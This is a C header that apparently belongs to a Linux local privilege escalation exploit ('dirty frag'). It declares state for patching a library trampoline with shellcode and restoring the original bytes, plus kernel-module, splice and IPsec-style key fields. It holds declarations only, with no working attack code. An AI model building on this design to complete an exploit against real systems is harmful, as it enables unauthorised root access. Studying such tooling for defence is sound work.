#ifndef LSPRIVILEGE_DIRTY_FRAG_ENGINE_STATE_H
#define LSPRIVILEGE_DIRTY_FRAG_ENGINE_STATE_H

#include <stddef.h>
#include <stdint.h>
#include "profile/dirty_frag_config.h"

#define DIRTY_FRAG_TARGET_PATH_MAX 64U

struct lspriv_dirty_frag_patch_restore {
    const char *lib;
    uint64_t tramp_aligned;
    uint8_t tramp_orig[16];
    uint64_t shell_off;
    uint32_t shell_padded;
    char shell_orig[1024];
    int valid;
};

typedef struct lspriv_dirty_frag_engine_state {
    char *libcxx_ko_target;
    int encap_port;
    int sender_port;
    uint32_t spi;
    uint8_t aes_key[32];
    uint32_t seq;
    struct lspriv_dirty_frag_patch_restore libcxx_r;
    unsigned char *ko_data;
    size_t ko_len;
    unsigned char *splice_data;
    size_t splice_len;
} lspriv_dirty_frag_engine_state;

#ifdef __cplusplus
extern "C" {
#endif

const lspriv_dirty_frag_config *lspriv_dirty_frag_cfg(void);
lspriv_dirty_frag_engine_state *lspriv_dirty_frag_state(void);

#ifdef __cplusplus
}
#endif

#endif
